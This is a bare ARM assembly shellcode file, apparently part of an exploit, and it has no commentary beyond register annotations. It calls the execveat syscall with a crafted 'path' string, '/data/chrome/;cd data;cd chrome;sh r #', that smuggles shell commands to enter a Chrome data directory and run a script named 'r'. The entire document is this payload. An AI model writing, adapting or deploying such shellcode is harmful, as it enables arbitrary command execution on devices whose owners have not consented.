.arm
.syntax unified
.global _start
_start:
    push {r4-r11, lr}
    sub sp, sp, #8
    adr r1, path
    str r1, [sp]
    mov r2, #0
    str r2, [sp, #4]
    mvn r0, #0x63          @ AT_FDCWD
    mov r2, sp             @ argv
    mov r3, #0             @ envp
    mov r4, #0             @ flags
    movw r7, #0x183        @ execveat
    svc #0
    add sp, sp, #8
    pop {r4-r11, pc}       @ return r0 = execveat result (never returns on success)
.balign 4
path:
    .asciz "/data/chrome/;cd data;cd chrome;sh r #"
